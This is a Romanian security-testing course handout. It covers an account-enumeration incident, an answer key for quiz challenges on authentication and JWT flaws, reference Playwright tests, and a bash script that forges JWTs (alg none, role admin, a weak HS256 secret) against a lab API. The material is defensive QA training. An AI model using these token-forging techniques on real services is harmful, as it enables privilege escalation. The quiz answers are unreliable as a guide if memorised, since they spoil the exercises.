În ianuarie 2022, un cercetător a raportat prin programul de bug bounty al Twitter (pe HackerOne) că un API al platformei răspundea, pentru o adresă de email sau un număr de telefon trimise de oricine, cu **contul Twitter asociat**, chiar dacă utilizatorul dezactivase în setările de confidențialitate opțiunea de a fi găsit după email sau telefon. Twitter a explicat ulterior că defectul fusese introdus printr-o actualizare a codului din iunie 2021 și l-a reparat după raport. În iulie 2022, un set de date cu aproximativ **5,4 milioane** de conturi, construit prin exploatarea acestei probleme înainte de reparare, a fost scos la vânzare pe un forum; Twitter a confirmat incidentul în august 2022. Combinarea datelor publice ale conturilor cu emailuri și numere de telefon private a expus în special conturile pseudonime.

![Foto 6 — Sediul Twitter din San Francisco](/images/sessions/security-testing-owasp/photos/sec_s3_twitter.jpg)
<span class="image-caption">**Foto 6** — Sediul Twitter din San Francisco, în 2022. Un singur răspuns diferit al unui API („acest email aparține contului X”), repetat de milioane de ori, a devenit un set de date cu milioane de identități. Sursa: osunpokeh, Wikimedia Commons, licență CC BY-SA 4.0 (https://commons.wikimedia.org/wiki/File:TwitterHeadquarters2022.jpg).</span>

**Lecția pentru QA:** enumerarea nu stă doar în formularul de login. Orice funcție care primește un identificator și răspunde diferit după cum acesta există (căutarea de prieteni, verificarea disponibilității unui nume, importul de contacte, `forgot`) intră în testul AU-01/AU-08, inclusiv cu setările de confidențialitate ale utilizatorului activate. Este aceeași familie de probleme ca incidentul Snapchat din Sesiunea 1: un API util, apelat de prea multe ori.

::: info 🧪 Exercițiu de reflexie
Pentru fiecare incident, scrie testul de regresie care l-ar fi prins, în formatul matricei 8.2 (ID, verificare, cum testezi, WSTG, rezultat așteptat). Apoi alege incidentul pentru care testul ar fi fost cel mai greu de automatizat în CI și explică de ce (indiciu: gândește-te la ce are nevoie fiecare test: un singur token, mii de cereri sau date reale de utilizatori).
:::

## Anexa: Soluții și indicații

::: details 🔑 Afișează soluțiile și indicațiile (click pentru a deschide)

### Soluțiile provocărilor interactive (Capitolul 9)

#### Provocarea 9.1 – Ce atac e și ce limită îl oprește? (`sec-s3-8`)

**Răspuns corect:** B) Password spraying: limita per cont nu se declanșează; e nevoie de limită per IP/rețea și MFA.

**Explicație:** B – corect: o parolă frecventă încercată pe multe conturi înseamnă password spraying. Fiecare cheie `email|IP` are un singur eșec, deci limita per cont nu se declanșează niciodată. Te protejează limita per IP/rețea, detecția globală a tiparului și MFA. A – greșit: brute force înseamnă multe parole pe UN cont, adică exact cazul pe care îl oprește limita actuală. C – greșit: credential stuffing folosește perechi reale e-mail+parolă din alte breșe, nu aceeași parolă peste tot (verificarea parolelor compromise ajută, dar nu e singura măsură). D – greșit: nu e vorba de coduri. E – greșit: tiparul (aceeași parolă, conturi diferite, un singur IP) e tipic automatizării. În raport precizezi întotdeauna CHEIA testată și scenariul rămas neacoperit.

#### Provocarea 9.2 – Codul HTTP standard pentru Rate Limiting (Anti Brute-Force) (`sec-s3-3`)

**Variante acceptate:** `429`, `429 too many requests`, `http 429`, `status 429`, `http/1.1 429 too many requests`, `http 429 too many requests`

**Explicație:** `429 Too Many Requests` (RFC 6585), ideal cu header-ul `Retry-After`, confirmă că endpoint-ul de autentificare limitează brute-force-ul și credential stuffing-ul. În FinPulse SECURE, după 5 încercări eșuate în 60 s pentru aceeași pereche email + IP, răspunsul e `429` cu `Retry-After: 60`. `401` e doar „parolă greșită” și nu dovedește că există o limită. Un `403` sau un `200` cu mesaj de eroare nu sunt semnalul standard pentru clienți și pentru monitorizare.

#### Provocarea 9.3 – Verificarea Flag-urilor pe Cookie-ul de Sesiune (`sec-s3-2`)

**Răspuns corect:** A + B + C

**Explicație:** A, B, C – corecte. `HttpOnly` împiedică un XSS să citească cookie-ul prin `document.cookie`. `Secure` trimite cookie-ul doar pe HTTPS. `SameSite=Lax`/`Strict` nu trimite cookie-ul la cereri cross-site de tip POST, deci e prima linie de apărare contra CSRF (S6). D – greșit: o sesiune valabilă 10 ani înseamnă că un cookie furat rămâne utilizabil ani de zile. Corect e un idle timeout scurt, o durată absolută limitată și revocare pe server la logout și la schimbarea parolei (WSTG-SESS-02, WSTG-SESS-07).

#### Provocarea 9.4 – Ce algoritm declară acest header JWT? (`sec-s3-9`)

**Variante acceptate:** `none`, `"none"`, `alg:none`, `alg: none`, `"alg":"none"`

**Explicație:** `none` – header-ul decodat e `{"alg":"none","typ":"JWT"}`, iar semnătura e goală (token-ul se termină cu `.`). Payload-ul cere `role: admin` pentru `sub 1003` (Vera, viewer). E atacul `alg: none`, oprit de pasul 2 din 6.2 (algoritmi fixați pe server, `algorithms: ['HS256']`): FinPulse secure răspunde `401`, iar cel vulnerabil îl acceptă (FP-SEC-301, 9.3 Critical). Base64url e o codificare, nu o criptare: oricine citește payload-ul. Decodezi local (`base64 -d`, `jwt_part`), niciodată pe site-uri publice. HS256 și RS256 sunt algoritmii legitimi, nu valoarea din acest token.

#### Provocarea 9.5 – Care observații sunt defecte de autentificare? (`sec-s3-5`)

**Răspuns corect:** A + B + C

**Explicație:** A – defect: mesajele diferite permit enumerarea conturilor (WSTG-IDNT-04). Verifică și diferența de timp de răspuns. B – defect: token-ul de reset trebuie trimis doar pe email (în lab: `GET /__lab/mailbox?to=…`). Dacă apare în răspuns, oricine poate reseta parola oricui (WSTG-ATHN-09). În VULNERABLE, token-ul e și previzibil: `base64(email:minut)`. C – defect: token-ul trebuie să fie de unică folosință, aleator (FinPulse SECURE: 32 de octeți, 15 minute, stocat ca hash) și să expire repede. D – corect, nu e defect: așa arată rate limiting-ul (FinPulse SECURE). E – corect, nu e defect: mesajul generic previne enumerarea.

#### Provocarea 9.6 – Ce parole noi respinge politica FinPulse secure? (`sec-s3-10`)

**Răspuns corect:** A + B + D

**Explicație:** A – corect: are 10 caractere (sub 12) și e oricum în lista blocată (parola publică a contului de test). B – corect: are exact 12 caractere, dar e în lista de parole compromise. D – corect: `FinPulse2026!` e blocată, iar comparația nu ține cont de majuscule, deci și varianta cu litere mici e respinsă. C – greșit: are 33 de caractere și nu e în listă, deci e acceptată. NIST 800-63B și ASVS 5.0 nu cer simboluri sau majuscule, iar o frază lungă e bună. E – greșit: are 18 caractere și nu e în listă, deci e acceptată. Mesajul așteptat: `Password must be at least 12 characters and not a commonly used password`.

#### Provocarea 9.7 – Ce claim JWT revocă toate sesiunile la schimbarea parolei? (`sec-s3-13`)

**Variante acceptate:** `ver`, `"ver"`, `ver claim`

**Explicație:** `ver` – payload-ul FinPulse secure e `{"sub","tid","role","ver","jti","exp","iss","aud"}` (în modul vulnerabil apare în plus `iat`). La schimbarea sau resetarea parolei, `tokenVersion++`, deci orice token cu `ver` vechi e respins (pasul 6 din 6.2). O singură scriere revocă TOATE token-urile utilizatorului. `jti` e id-ul unic folosit de deny-list la logout (revocă UN token), `exp` e expirarea, `sub` e utilizatorul, iar `tokenVersion` e câmpul din baza de date, nu claim-ul. Cele trei controale obligatorii la schimbarea parolei (3.2): parola curentă, politica și revocarea sesiunilor (plus notificarea pe e-mail).

#### Provocarea 9.8 – Unde e cheia contului în acest schimb HTTP? (`sec-s3-11`)

**Răspuns corect:** Linia 6: `{"message":"Reset link sent","debugToken":"YWxpY2VAYWxwaGEuZmlucHVsc2UudGVzdDoyOTk0NTQwMA=="}`

**Explicație:** Linia 6: token-ul de resetare apare chiar în răspunsul API (`debugToken`), iar decodat din Base64 e `alice@alpha.finpulse.test:29945400`, adică e-mail + minutul Unix (2026-12-08 10:00 UTC). E predictibil, nu expiră și poate fi refolosit (FP-SEC-302, 9.3 Critical). Cu el, `POST /api/v1/auth/reset` schimbă parola. Fluxul corect (4.1): răspuns identic pentru orice e-mail (`If the account exists, a reset link was sent`), token de 32 de octeți aleatori (64 hex), păstrat pe server doar ca SHA-256, folosit o singură dată, valabil 15 minute, livrat doar pe e-mail (în lab: `GET /__lab/mailbox`). Liniile 1–5 sunt o cerere și niște header-e normale.

#### Provocarea 9.9 – Testarea Revocării Reale a Sesiunii pe Server (`sec-s3-1`)

**Răspuns corect:**

1. Autentifică-te pe staging și capturează header-ul `Authorization` sau cookie-ul de sesiune din DevTools
2. Execută Sign Out din aplicație și confirmă redirecționarea la ecranul de login
3. Retrimite o cerere protejată (`GET /api/v1/workspace`) din Postman/curl folosind credențialul capturat
4. Verifică faptul că serverul respinge cererea cu `401 Unauthorized` (orice `200 OK` este bug de securitate)

**Explicație:** Ștergerea token-ului din `localStorage` nu revocă accesul dacă backend-ul continuă să accepte token-ul capturat anterior.

#### Provocarea 9.10 – Code review: handler-ul de logout (`sec-s3-6`)

**Răspuns corect:** A) Nu revocă nimic pe server: token-ul capturat rămâne valid până la `exp`.

**Explicație:** A – corect: ștergerea cookie-ului afectează doar browserul. Un token deja capturat (copiat din DevTools, ajuns într-un log sau într-un fișier HAR) merge în continuare. În FinPulse SECURE, logout-ul pune `jti` pe lista de revocare, iar `requireAuth` respinge token-ul cu `401` „Token revoked” (testul din `sec-s3-1`). B – greșit: header-ele se setează înainte de trimiterea body-ului, deci ordinea din cod e corectă. C – greșit: un logout prin `GET` poate fi declanșat cross-site (logout CSRF), deci `POST` e corect. D – greșit: `*` nu are legătură cu revocarea și nici nu funcționează cu credentials.

#### Provocarea 9.11 – De ce trebuia respins acest JWT? (`sec-s3-4`)

**Răspuns corect:** Linia 1: `HEADER    {"alg":"none","typ":"JWT"}`

**Explicație:** Linia 1: `alg: none` înseamnă token nesemnat. Dacă serverul îl acceptă, oricine își poate scrie singur payload-ul (de exemplu `"role":"admin"`) – CWE-347, WSTG-SESS-10, incidentul de bibliotecă JWT din 2015. Remediere (FinPulse SECURE): algoritm fixat pe server (`algorithms: ['HS256']` cu un secret aleator de 64 de octeți, sau RS256), respingerea lui `none`, validarea `exp`/`iss`/`aud`, iar rolul se citește din baza de date. Liniile 2–4 arată claims normale (expirare de 15 minute, emitent și audiență corecte), iar linia 5 e doar consecința: răspunsul 200 e dovada pentru raport.

#### Provocarea 9.12 – Confuzia RS256 → HS256: ce pas o oprește? (`sec-s3-12`)

**Răspuns corect:** A) Algoritmul fixat pe server (`algorithms: ['RS256']`).

**Explicație:** A – corect: pasul 2 din 6.2. Dacă biblioteca alege algoritmul din header, verifică „corect” o semnătură HMAC făcută cu o cheie publică pe care o știe oricine. Fixând lista de algoritmi pe server, token-ul HS256 e respins cu `401`. B – greșit: serverul nu folosește un secret HS256, iar problema e că acceptă algoritmul ales de atacator. C – greșit: `exp` (pasul 4) nu are legătură cu semnătura falsă. D – greșit: criptarea ascunde conținutul, dar nu împiedică falsificarea. E – greșit: cheia nouă ar fi tot publică, deci atacul ar continua. Același pas oprește și `alg: none` (cu variantele `None`, `NONE`).

#### Provocarea 9.13 – Testul de manipulare JWT, în ordine (`sec-s3-7`)

**Răspuns corect:**

1. Autentifică-te ca `viewer_user` (`vera@alpha.finpulse.test`) și copiază JWT-ul din răspunsul `POST /api/v1/auth/login`
2. Decodează local header-ul și payload-ul (base64url), fără să lipești token-ul într-un site extern
3. Construiește token-ul modificat: header `{"alg":"none"}`, payload cu `"role":"admin"`, semnătură goală (token terminat în `.`)
4. Trimite `GET /api/v1/admin/users` cu `Authorization: Bearer <token modificat>`
5. Compară: în SECURE trebuie `401 Unauthorized`; un `200` în VULNERABLE e bug Critical, raportat cu ambele răspunsuri

**Explicație:** Token legitim → decodare locală (un JWT conține date personale, nu-l lipești în unelte online) → manipulare (`alg:none` + rol) → cerere la o rută de admin → comparație VULNERABLE vs SECURE. Pe aceeași schemă testezi și `exp` (un token expirat trebuie să dea `401`) și o semnătură HS256 cu secretul slab `secret` (S2: `/.env`). Remedierea: algoritm fixat, `exp`/`iss`/`aud` validate, rolul citit din baza de date, nu din token.

#### Provocarea 9.14 – Token scurt + refresh rotit: ce e defect după logout? (`sec-s3-15`)

**Răspuns corect:** C) La +30 min, același access token e încă acceptat pe `GET /api/v1/profile`.

**Explicație:** C – defect: după 30 de minute access token-ul de 10 minute trebuia să fie expirat. Faptul că e acceptat înseamnă că `exp` nu e verificat (pasul 4 din 6.2), adică token-ul e valabil la nesfârșit (ca FP-SEC-303). A – acceptat prin design: cu modelul 3, access token-ul mai trăiește câteva minute după logout. Documentezi fereastra, dar nu e un bug. B – comportament corect: logout-ul revocă refresh token-ul. D – comportament corect: refolosirea unui refresh token rotit înseamnă furt, deci revoci familia. E – comportament corect, dar insuficient singur: ștergerea din browser nu revocă nimic pe server. Diferența față de sesiunea stateful (1.2): acolo logout-ul șterge rândul de pe server și efectul e imediat.

#### Provocarea 9.15 – Callback-ul OAuth care acceptă orice redirect (`sec-s3-14`)

**Răspuns corect:** Linia 2: `if (!req.query.redirect_uri.startsWith(client.redirectUri)) return res.status(400).end();`

**Explicație:** Linia 2: `startsWith` nu e o validare exactă. `https://app.finpulse.example/cb.attacker.example/x` sau `https://app.finpulse.example/cb@attacker.example` pot trece, iar codul de autorizare pleacă la atacator (preluarea contului prin SSO). Regula din 7.1: `redirect_uri` comparat EXACT cu valorile înregistrate. Liniile 3–4 sunt corecte (`state` anti-CSRF, PKCE pentru clienții publici). Clientul verifică în plus că `state` e cel trimis de el. Linia 5 leagă codul de `code_challenge`. Linia 6 e sigură DOAR după o validare exactă la linia 2. Aceeași capcană „starts with / ends with” apare și la CORS (S2).

### Exercițiile de reflexie – indicații

- **Capitolul 2 (codul de 6 cifre):** 1.000.000 de coduri în 10 minute înseamnă 100.000 de încercări pe minut; la 200 de încercări pe minut per IP, atacatorului îi trebuie cel puțin **500 de IP-uri** (fără să numeri cererile pierdute). Limitarea care face atacul imposibil indiferent de numărul de IP-uri este **invalidarea codului după 3–5 încercări greșite** (plus limita per cont); cu 5 încercări per cod, probabilitatea de a ghici este de 5 la un milion.
- **Bonus (testele de regresie):** B.1 → AU-15 (`jwt_audit.sh` + un caz HS256 semnat cu cheia publică, dacă serverul folosește RS256); B.2 → un rând nou „codul de reset este invalidat după 5 încercări greșite, inclusiv în paralel”; B.3 → AU-01/AU-08 extins la API-ul de căutare a contactelor, cu setarea de confidențialitate activă. Cel mai greu de automatizat în CI este B.2: are nevoie de multe cereri, de paralelism controlat și de un mediu care să nu fie protejat de alte limite (WAF) care ar masca rezultatul; se rulează rar, pe un mediu dedicat.

### Misiunea practică – rezultatele de referință ale matricei

Rezultatele așteptate sunt cele din coloanele „FinPulse vuln” și „FinPulse secure” ale tabelului 8.2. Punctele pe care trebuie să le explice cursantul: AU-02 „trece” în vulnerabil doar pentru că MD5 este rapid; AU-12 trece în ambele moduri; AU-15 are în vulnerabil un singur caz respins (payload modificat cu semnătura originală); AU-10 trece în securizat după remedierea FP-SEC-306 din lab v4 (la prima rulare, run 48079511564, pica: `RT1 → 200`).

### Misiunea practică – remedierea FP-SEC-306 (commit `175f143`)

Remedierea reală din `lab/src/routes/auth.js` (modul securizat): funcția `invalidateResetTokens(userId)` șterge din `state.resetTokens` toate intrările cu același `userId`. Este apelată (1) la `POST /auth/forgot`, **înainte** de a salva token-ul nou, deci doar cel mai nou link este valid (testul „issuing a new reset link invalidates the older one”); (2) la un `POST /auth/reset` reușit, deci token-ul folosit și orice alt token restant dispar împreună (testul misiunii); (3) la un `POST /auth/change-password` reușit, alături de `tokenVersion++` (testul „a password change invalidates every outstanding reset link”). Emailurile rămân în inbox, dar link-urile din ele nu mai funcționează. O remediere doar la `reset` ar fi lăsat deschise două variante: un link vechi folosit **înaintea** celui nou și un link emis înainte de o schimbare de parolă. O alternativă echivalentă: token-ul de resetare poartă valoarea curentă `tokenVersion` și este acceptat doar dacă aceasta nu s-a schimbat între timp.

### Misiunea practică – soluția de referință pentru testele Playwright

Fișierul complet `security-tests/tests/s3/session-hardening.spec.ts` (ultimele trei teste sunt cele ale misiunii: testul AU-10 și cele două teste de retest pentru FP-SEC-306):

```typescript
import type { APIRequestContext } from '@playwright/test';
import { test, expect, knownVulnerability, USERS, bearer, forgeJwt, setCookies } from '../../lib/fixtures';

// S3 – extra checks from the handout (Session 3, chapters 2, 4, 5, 6 and the mission)
// WSTG-SESS-03 (fixation / rotation), WSTG-SESS-07 (timeout), WSTG-ATHN-03 (lockout), WSTG-ATHN-09 (reset), WSTG-SESS-10 (JWT)
const claims = (jwt: string): Record<string, unknown> =>
  JSON.parse(Buffer.from(jwt.split('.')[1], 'base64url').toString('utf8'));

test.describe('S3 · session hardening (handout extras)', () => {
  test.beforeEach(async ({ lab }) => lab.reset());

  test('every login issues a new token id (jti) – no session fixation', async ({ lab }) => {
    const a = claims(await lab.login(USERS.alice));
    const b = claims(await lab.login(USERS.alice));
    expect(a.jti).toBeTruthy();
    expect(a.jti).not.toEqual(b.jti);
  });

  test('access token lifetime is 15 minutes (exp ≈ now + 900 s)', async ({ lab }) => {
    // the secure build signs with jsonwebtoken { noTimestamp: true } → no "iat" claim, so we compare exp with the clock
    const c = claims(await lab.login(USERS.alice));
    const left = Number(c.exp) - Math.floor(Date.now() / 1000);
    expect(left).toBeGreaterThan(870);
    expect(left).toBeLessThanOrEqual(900);
    expect(c).toMatchObject({ iss: 'finpulse', aud: 'finpulse-api', sub: '1001' });
  });

  test('a tampered payload with the original signature is rejected', async ({ lab, request }) => {
    // passes in BOTH modes: the vulnerable build checks HS256 signatures – the bugs are alg "none" and the weak secret
    const token = await lab.login(USERS.vera);
    const [h, , s] = token.split('.');
    const forged = { ...claims(token), role: 'admin' };
    const tampered = `${h}.${Buffer.from(JSON.stringify(forged)).toString('base64url')}.${s}`;
    const r = await request.get('/api/v1/admin/users', { headers: bearer(tampered) });
    expect(r.status()).toBe(401);
  });

  test('a token for a user that does not exist is rejected', async ({ request, labMode }) => {
    knownVulnerability(labMode, 'A07 claims trusted without a DB user ("ghost" admin)');
    const ghost = forgeJwt({ sub: '9999', tid: 't-beta', role: 'admin' }, 'none');
    const r = await request.get('/api/v1/admin/users', { headers: bearer(ghost) });
    expect(r.status()).toBe(401);
  });

  test('rate limit cannot be bypassed by changing the e-mail letter case', async ({ lab, labMode }) => {
    knownVulnerability(labMode, 'A07 no rate limiting');
    for (let i = 1; i <= 5; i += 1) {
      expect((await lab.loginResponse(USERS.vera.email, `wrong-${i}`)).status()).toBe(401);
    }
    const r = await lab.loginResponse(USERS.vera.email.toUpperCase(), USERS.vera.password);
    expect(r.status()).toBe(429);
  });

  test('logout clears the session cookie', async ({ lab, request }) => {
    const token = await lab.login(USERS.alice);
    const r = await request.post('/api/v1/auth/logout', { headers: bearer(token) });
    expect(r.status()).toBe(200);
    const cleared = setCookies(r).find((c) => c.startsWith('fp_session=')) ?? '';
    expect(cleared).toMatch(/^fp_session=;/);
    expect(cleared).toContain('Expires=Thu, 01 Jan 1970');
  });

  // FP-SEC-306 (found in S3, FIXED in lab v4): a user has at most one valid reset link. Tokens are taken from the lab
  // mailbox (secure) or from the debugToken of the response (vulnerable: base64(email:minute) – reusable, never expires),
  // so the vulnerable project fails on the real finding, not on a missing mailbox.
  const resetTokens = async (request: APIRequestContext, count: number): Promise<string[]> => {
    const debug: string[] = [];
    for (let i = 0; i < count; i += 1) {
      const r = await request.post('/api/v1/auth/forgot', { data: { email: USERS.alice.email } });
      const b = await r.json();
      if (b.debugToken) debug.push(b.debugToken);
    }
    if (debug.length) return debug;
    const mail = await (await request.get(`/__lab/mailbox?to=${encodeURIComponent(USERS.alice.email)}`)).json();
    return mail.messages.map((m: { token: string }) => m.token);
  };

  test('mission: an older reset link stops working once the password was reset', async ({ request, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-306 outstanding reset tokens stay valid after a successful reset');
    const [older, newer] = await resetTokens(request, 2);
    expect((await request.post('/api/v1/auth/reset', { data: { token: newer, newPassword: 'Alpha#2026-Reset-01' } })).status()).toBe(200);
    const again = await request.post('/api/v1/auth/reset', { data: { token: older, newPassword: 'Alpha#2026-Reset-02' } });
    expect(again.status()).toBe(400);
    expect(await again.json()).toEqual({ error: 'invalid_token', message: 'Reset token is invalid or expired' });
  });

  test('FP-SEC-306 retest: issuing a new reset link invalidates the older one (no reset needed)', async ({ request, lab, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-306 older reset tokens stay valid after a newer one is issued');
    const [older, newer] = await resetTokens(request, 2);
    const viaOlder = await request.post('/api/v1/auth/reset', { data: { token: older, newPassword: 'Alpha#2026-Reset-01' } });
    expect(viaOlder.status()).toBe(400);
    // the newest link still works – and the old password is gone
    expect((await request.post('/api/v1/auth/reset', { data: { token: newer, newPassword: 'Alpha#2026-Reset-02' } })).status()).toBe(200);
    expect((await lab.loginResponse(USERS.alice.email, USERS.alice.password)).status()).toBe(401);
    expect((await lab.loginResponse(USERS.alice.email, 'Alpha#2026-Reset-02')).status()).toBe(200);
  });

  test('FP-SEC-306 retest: a password change invalidates every outstanding reset link', async ({ request, lab, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-306 reset tokens survive a password change');
    const [pending] = await resetTokens(request, 1);
    const h = await lab.as(USERS.alice);
    const changed = await request.post('/api/v1/auth/change-password', {
      headers: h, data: { currentPassword: USERS.alice.password, newPassword: 'Alpha#2026-Changed-01' },
    });
    expect(changed.status()).toBe(200);
    const r = await request.post('/api/v1/auth/reset', { data: { token: pending, newPassword: 'Alpha#2026-Reset-09' } });
    expect(r.status()).toBe(400);
    expect((await lab.loginResponse(USERS.alice.email, 'Alpha#2026-Changed-01')).status()).toBe(200);
  });
});
```

### Misiunea practică – `jwt_audit.sh`

Scriptul complet din `examples/s3/tools/` (baza pentru bonusul misiunii):

```bash
#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 3 · jwt_audit.sh – 6 negative JWT checks for one protected route
# Usage: bash jwt_audit.sh <BASE> <legitimate JWT> [route]      e.g.  bash jwt_audit.sh http://localhost:3001 "$TOKEN" /api/v1/admin/users
# Exit code 1 if ANY forged token is accepted (status != 401) → can stop a CI job.
# ⚖️ Only against your own lab / test environment, only with tokens issued to your test accounts.
set -u
BASE="${1:?BASE}"; TOKEN="${2:?JWT}"; ROUTE="${3:-/api/v1/admin/users}"
b64url() { printf '%s' "$1" | base64 | tr -d '\n=' | tr '+/' '-_'; }
part()   { local s; s=$(printf '%s' "$TOKEN" | cut -d. -f"$1" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; }
hs256()  { printf '%s' "$1" | openssl dgst -sha256 -hmac "$2" -binary | base64 | tr -d '=\n' | tr '+/' '-_'; }
H=$(printf '%s' "$TOKEN" | cut -d. -f1); S=$(printf '%s' "$TOKEN" | cut -d. -f3)
PAY=$(part 2)
ADMIN=$(printf '%s' "$PAY" | sed -E 's/"role":"[a-z]+"/"role":"admin"/')
NOW=$(date +%s)
EXPIRED=$(printf '%s' "$PAY" | sed -E "s/\"exp\":[0-9]+/\"exp\":$(( NOW - 3600 ))/")
OTHER_AUD=$(printf '%s' "$PAY" | sed -E 's/"aud":"[^"]*"/"aud":"another-service"/')
HN=$(b64url '{"alg":"none","typ":"JWT"}'); HS=$(b64url '{"alg":"HS256","typ":"JWT"}')
declare -a NAMES TOKENS
NAMES+=("alg none + role admin");             TOKENS+=("$HN.$(b64url "$ADMIN").")
NAMES+=("alg NONE (upper case)");             TOKENS+=("$(b64url '{"alg":"NONE","typ":"JWT"}').$(b64url "$ADMIN").")
NAMES+=("payload changed, original sig");     TOKENS+=("$H.$(b64url "$ADMIN").$S")
NAMES+=("HS256 signed with 'secret'");        TOKENS+=("$HS.$(b64url "$ADMIN").$(hs256 "$HS.$(b64url "$ADMIN")" secret)")
NAMES+=("expired 1h ago, signed 'secret'");   TOKENS+=("$HS.$(b64url "$EXPIRED").$(hs256 "$HS.$(b64url "$EXPIRED")" secret)")
NAMES+=("other audience, signed 'secret'");   TOKENS+=("$HS.$(b64url "$OTHER_AUD").$(hs256 "$HS.$(b64url "$OTHER_AUD")" secret)")
fail=0
printf '%-36s %s\n' "check ($ROUTE)" "status"
for i in "${!NAMES[@]}"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$BASE$ROUTE" -H "Authorization: Bearer ${TOKENS[$i]}")
  verdict="OK"; [ "$code" != "401" ] && { verdict="ACCEPTED → finding"; fail=1; }
  printf '%-36s %s  %s\n' "${NAMES[$i]}" "$code" "$verdict"
done
exit $fail
```
:::
